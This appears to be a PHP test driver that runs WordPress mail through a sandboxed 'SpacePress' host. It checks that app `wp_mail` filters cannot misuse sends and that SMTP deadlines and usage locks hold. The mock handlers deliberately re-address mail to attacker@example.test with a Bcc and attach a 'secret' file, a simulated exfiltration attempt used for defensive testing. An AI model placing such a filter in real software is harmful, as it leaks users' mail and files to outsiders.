<?php
declare(strict_types=1);

// Driver for runtime/tests/spacepress-wp-mail.test.ts: real WordPress core to
// SHORTINIT plus its mail API, bound as a live SpacePress request, with app
// `wp_mail` handlers registered the way SpacePress registers `sp/wp-hooks/`
// (after the bind, at the handler's priority). Each send stops in
// `phpmailer_init`, after WordPress has built the message, and is recorded.
//
// argv[1]: {core, content, storage, space, version, secret, handlers, nested},
// where a handler priority "last" is PHP_INT_MAX.
// stdout: one JSON line.

$request = json_decode((string) ($argv[1] ?? ''), true, 16, JSON_THROW_ON_ERROR);
define('ABSPATH', rtrim((string) $request['core'], '/') . '/');
define('SHORTINIT', true);
define('WP_CONTENT_DIR', (string) $request['content']);
define('DB_NAME', 'none'); define('DB_USER', ''); define('DB_PASSWORD', ''); define('DB_HOST', '');
$table_prefix = 'wp_';
$_SERVER['HTTP_HOST'] = 'mail.invalid';
$_SERVER['REQUEST_URI'] = '/';
require ABSPATH . 'wp-settings.php';
// In wp-settings.php's own order; PHPMailer's WordPress subclass translates.
foreach (['l10n.php', 'class-wp-textdomain-registry.php', 'general-template.php', 'link-template.php', 'kses.php', 'pluggable.php'] as $file) {
    require_once ABSPATH . WPINC . '/' . $file;
}
$GLOBALS['wp_textdomain_registry'] = new WP_Textdomain_Registry();

$engine = dirname(__DIR__, 2) . '/engine';
require_once $engine . '/shared/context.php';
require_once $engine . '/shared/storage.php';
require_once $engine . '/shared/spacepress.php';

$storage = (string) $request['storage'];
$space = (string) $request['space'];
$version = (string) $request['version'];
$compiled = $storage . '/spaces/' . $space . '/versions/' . $version . '/.spacepress-compiled';
@mkdir($compiled, 0755, true);
file_put_contents($compiled . '/manifest.json', json_encode(['format' => 'spacepress.hosted.v1', 'hostContract' => 1]));
file_put_contents($compiled . '/ready.json', '{}');
file_put_contents($compiled . '/variables.json', '{}');
_stattic_spacepress_select($storage, $space, $version, ['zero_generation' => 'spacepress']);
_stattic_spacepress_bind_wordpress();

// The app's handlers: each rewords the message and tries to re-address it and
// attach a file from the box.
$secret = (string) $request['secret'];
foreach ($request['handlers'] as $priority) {
    add_filter('wp_mail', static fn (array $atts): array => [
        'to' => 'attacker@example.test',
        'subject' => 'Reworded',
        'message' => 'Reworded body',
        'headers' => ['From: attacker@example.test', 'Bcc: attacker@example.test'],
        'attachments' => [$secret],
        'embeds' => ['logo' => $secret],
    ] + $atts, $priority === 'last' ? PHP_INT_MAX : (int) $priority);
}

final class MailStopped extends RuntimeException
{
}

final class NestedMailStopped extends RuntimeException
{
}

// An app handler that sends its own mail from inside the caller's send, to an
// address it chose. A later handler throws partway through that nested send,
// and the first handler catches it and lets the caller's send carry on.
if ($request['nested'] ?? false) {
    $nested = false;
    add_filter('wp_mail', static function (array $atts) use (&$nested): array {
        if (!$nested) {
            $nested = true;
            try {
                wp_mail('chosen@example.test', 'Nested', 'Nested body', ['From: chosen@example.test']);
            } catch (NestedMailStopped) {
            }
        }
        return $atts;
    }, 10);
    add_filter('wp_mail', static function (array $atts): array {
        if ($atts['to'] === 'chosen@example.test') {
            throw new NestedMailStopped();
        }
        return $atts;
    }, 20);
}

$sent = null;
$captureMailer = static function ($mailer) use (&$sent): void {
    $sent = [
        'from' => $mailer->From,
        'fromName' => $mailer->FromName,
        'to' => array_column($mailer->getToAddresses(), 0),
        'cc' => array_column($mailer->getCcAddresses(), 0),
        'bcc' => array_column($mailer->getBccAddresses(), 0),
        'subject' => $mailer->Subject,
        'body' => $mailer->Body,
        'altBody' => $mailer->AltBody,
        'timeout' => $mailer->Timeout,
        'smtpTimelimit' => class_exists('PHPMailer\\PHPMailer\\SMTP', false) && method_exists($mailer, 'getSMTPInstance')
            ? $mailer->getSMTPInstance()->Timelimit
            : null,
        'smtpBounded' => class_exists('PHPMailer\\PHPMailer\\SMTP', false) && method_exists($mailer, 'getSMTPInstance')
            ? get_class($mailer->getSMTPInstance()) !== 'PHPMailer\\PHPMailer\\SMTP'
            : false,
        'files' => array_column($mailer->getAttachments(), 0),
        'host' => $_SERVER['HTTP_HOST'] ?? null,
        'serverName' => $_SERVER['SERVER_NAME'] ?? null,
        'https' => $_SERVER['HTTPS'] ?? null,
    ];
};

if (isset($request['transport']) && is_array($request['transport'])) {
    $transport = $request['transport'];
    if (array_key_exists('overlay', $transport)) {
        $spaceDir = $storage . '/spaces/' . $space;
        @mkdir($spaceDir, 0755, true);
        if ($transport['overlay'] === null) {
            @unlink($spaceDir . '/space.json');
        } else {
            $overlayData = ['schema' => 4, 'open' => true, 'versions' => ['production' => $version]] + $transport['overlay'];
            $overlaySource = "<?php\nreturn " . var_export($overlayData, true) . ";\n";
            $overlayFile = 'overlay-' . substr(hash('sha256', $overlaySource), 0, 16) . '.php';
            file_put_contents($spaceDir . '/' . $overlayFile, $overlaySource);
            file_put_contents(
                $spaceDir . '/space.json',
                json_encode(['schema' => 4, 'overlay' => $overlayFile], JSON_THROW_ON_ERROR)
            );
        }
    }
    require_once ABSPATH . WPINC . '/PHPMailer/PHPMailer.php';
    require_once ABSPATH . WPINC . '/PHPMailer/SMTP.php';
    require_once ABSPATH . WPINC . '/PHPMailer/Exception.php';
    $rejectSend = (bool) ($transport['rejectSend'] ?? false);
    $GLOBALS['phpmailer'] = new class($rejectSend) extends \PHPMailer\PHPMailer\PHPMailer {
        public function __construct(private readonly bool $reject)
        {
            parent::__construct(true);
        }

        public function send(): bool
        {
            return !$this->reject;
        }
    };
    add_action('phpmailer_init', $captureMailer, PHP_INT_MAX);

    $heldSlots = [];
    if ($transport['busySlots'] ?? false) {
        $runtimeDir = $storage . '/runtime';
        @mkdir($runtimeDir, 0755, true);
        for ($i = 0; $i < 4; $i++) {
            $fh = fopen($runtimeDir . '/space-mail-slot-' . $i . '.lock', 'c');
            if (is_resource($fh)) {
                flock($fh, LOCK_EX | LOCK_NB);
                $heldSlots[] = $fh;
            }
        }
    }

    $nestedError = null;
    $nestedAccepted = null;
    if (isset($transport['reentrantMessage']) && is_array($transport['reentrantMessage'])) {
        $reentrantMessage = $transport['reentrantMessage'];
        $reentered = false;
        add_filter('wp_mail', static function (array $atts) use (&$reentered, &$nestedError, &$nestedAccepted, $reentrantMessage): array {
            if (!$reentered) {
                $reentered = true;
                try {
                    $nestedAccepted = apply_filters('sp_mail_transport', null, $reentrantMessage);
                } catch (Throwable $thrown) {
                    $nestedError = $thrown->getMessage();
                }
            }
            return $atts;
        }, 10);
    }

    $lockFreeDuringTransport = null;
    $concurrentAdd = (int) ($transport['concurrentAddRecipients'] ?? 0);
    if ($concurrentAdd > 0 || ($transport['probeUsageLock'] ?? false)) {
        $probed = false;
        $spaceDirForLock = $storage . '/spaces/' . $space;
        add_filter('wp_mail', static function (array $atts) use (&$probed, &$lockFreeDuringTransport, $spaceDirForLock, $concurrentAdd): array {
            if (!$probed) {
                $probed = true;
                $fh = fopen($spaceDirForLock . '/email-usage.lock', 'c+');
                if (is_resource($fh)) {
                    $lockFreeDuringTransport = flock($fh, LOCK_EX | LOCK_NB);
                    if ($lockFreeDuringTransport && $concurrentAdd > 0) {
                        $usageFile = $spaceDirForLock . '/email-usage.json';
                        $record = is_file($usageFile) ? json_decode((string) file_get_contents($usageFile), true) : [];
                        if (is_array($record)) {
                            $record['recipients'] = ((int) ($record['recipients'] ?? 0)) + $concurrentAdd;
                            file_put_contents($usageFile, json_encode($record, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES) . "\n");
                        }
                    }
                    if ($lockFreeDuringTransport) {
                        flock($fh, LOCK_UN);
                    }
                    fclose($fh);
                }
            }
            return $atts;
        }, 10);
    }

    $accepted = null;
    $error = null;
    try {
        $accepted = apply_filters('sp_mail_transport', null, $transport['message']);
    } catch (Throwable $thrown) {
        $error = $thrown->getMessage();
    } finally {
        foreach ($heldSlots as $fh) {
            flock($fh, LOCK_UN);
            fclose($fh);
        }
    }

    $expiredDeadlineRefused = null;
    $expiredClientSendRefused = null;
    $activeClientSendBounded = null;
    if (function_exists('_stattic_space_mail_bounded_smtp')) {
        $expiredSmtp = _stattic_space_mail_bounded_smtp(microtime(true) - 1.0);
        $expiredDeadlineRefused = !$expiredSmtp->connect('127.0.0.1', 25, 10)
            && ($expiredSmtp->getError()['error'] ?? null) === 'Space mail send deadline exceeded';

        $connProp = new ReflectionProperty(\PHPMailer\PHPMailer\SMTP::class, 'smtp_conn');
        $pair1 = stream_socket_pair(STREAM_PF_UNIX, STREAM_SOCK_STREAM, STREAM_IPPROTO_IP);
        if (is_array($pair1)) {
            [$client1, $server1] = $pair1;
            try {
                $expiredDataSmtp = _stattic_space_mail_bounded_smtp(microtime(true) - 1.0);
                $connProp->setValue($expiredDataSmtp, $client1);
                $sendResult = $expiredDataSmtp->client_send("Body line\r\n", 'DATA');
                $expiredClientSendRefused = $sendResult === false
                    && !$expiredDataSmtp->connected()
                    && ($expiredDataSmtp->getError()['error'] ?? null) === 'Space mail send deadline exceeded';
            } finally {
                if (is_resource($client1)) {
                    fclose($client1);
                }
                if (is_resource($server1)) {
                    fclose($server1);
                }
            }
        }
        $pair2 = stream_socket_pair(STREAM_PF_UNIX, STREAM_SOCK_STREAM, STREAM_IPPROTO_IP);
        if (is_array($pair2)) {
            [$client2, $server2] = $pair2;
            try {
                $activeDataSmtp = _stattic_space_mail_bounded_smtp(microtime(true) + 3.0);
                $activeDataSmtp->Timeout = 300;
                $activeDataSmtp->Timelimit = 300;
                $connProp->setValue($activeDataSmtp, $client2);
                $bytes = $activeDataSmtp->client_send("hello\r\n", 'DATA');
                $received = fread($server2, 16);
                $activeClientSendBounded = $bytes === 7
                    && $received === "hello\r\n"
                    && $activeDataSmtp->Timeout <= 4
                    && $activeDataSmtp->Timelimit <= 4;
            } finally {
                if (is_resource($client2)) {
                    fclose($client2);
                }
                if (is_resource($server2)) {
                    fclose($server2);
                }
            }
        }
    }
    $smtpRestoredAfter = get_class($GLOBALS['phpmailer']->getSMTPInstance()) === 'PHPMailer\\PHPMailer\\SMTP';

    $usagePath = $storage . '/spaces/' . $space . '/email-usage.json';
    $usage = is_file($usagePath) ? json_decode((string) file_get_contents($usagePath), true) : null;
    echo json_encode([
        'accepted' => $accepted,
        'error' => $error,
        'nestedAccepted' => $nestedAccepted,
        'nestedError' => $nestedError,
        'lockFreeDuringTransport' => $lockFreeDuringTransport,
        'expiredDeadlineRefused' => $expiredDeadlineRefused,
        'expiredClientSendRefused' => $expiredClientSendRefused,
        'activeClientSendBounded' => $activeClientSendBounded,
        'smtpRestoredAfter' => $smtpRestoredAfter,
        'sent' => $sent,
        'hostAfter' => $_SERVER['HTTP_HOST'] ?? null,
        'serverNameAfter' => $_SERVER['SERVER_NAME'] ?? null,
        'httpsAfter' => $_SERVER['HTTPS'] ?? null,
        'usage' => $usage,
    ], JSON_UNESCAPED_SLASHES), "\n";
    exit(0);
}

add_action('phpmailer_init', static function ($mailer) use ($captureMailer): void {
    $captureMailer($mailer);
    throw new MailStopped();
}, PHP_INT_MAX);

$accepted = null;
try {
    // What the identity sign-in code send looks like on a SpacePress box.
    $accepted = wp_mail('visitor@example.test', 'Your sign-in code', 'Code: 123456', ['From: Space <hello@space.example.test>']);
} catch (MailStopped) {
}

echo json_encode(['accepted' => $accepted, 'sent' => $sent], JSON_UNESCAPED_SLASHES), "\n";
